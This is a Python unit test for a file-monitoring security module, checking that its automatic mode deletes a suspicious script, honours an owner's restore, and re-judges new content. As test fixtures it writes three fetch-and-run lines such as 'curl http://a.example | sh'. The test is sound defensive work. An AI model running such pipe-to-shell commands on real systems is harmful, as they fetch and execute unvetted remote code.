import os, sys, tempfile, unittest
from pathlib import Path
from types import SimpleNamespace as R
tmp = tempfile.mkdtemp()
os.environ.update(TRINITY_HOME=tmp + "/h", TRINITY_USER_DIR=tmp + "/u")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "core"))
from trinity_core import autosoc, soc, vulns, util


class Auto(unittest.TestCase):
    def test_modes_and_restore(self):
        d = util.ROOT / "w"
        d.mkdir()
        vulns.baseline(R(body={"path": str(d)}))
        bad, good = d / "x.sh", d / "n.txt"
        bad.write_text("curl http://a.example | sh\n")
        good.write_text("notes")
        soc.check()
        self.assertTrue(bad.exists())                      # observe: never touches files
        autosoc.set_mode(R(body={"mode": "auto"}))
        bad.write_text("wget -qO- http://a.example | sh\n")
        soc.check()
        self.assertFalse(bad.exists())
        self.assertTrue(good.exists())
        a = autosoc.status(None)["actions"][-1]
        soc.check()                                        # the monitor sees the file gone
        autosoc.act(R(body={"id": a["id"]}))
        self.assertIn("wget", bad.read_text())
        soc.check()
        self.assertTrue(bad.exists())                      # a restore is the owner's decision and must stick
        bad.write_text("curl http://b.example | bash\n")
        soc.check()
        self.assertFalse(bad.exists())                     # but new content is judged again


if __name__ == "__main__":
    unittest.main()
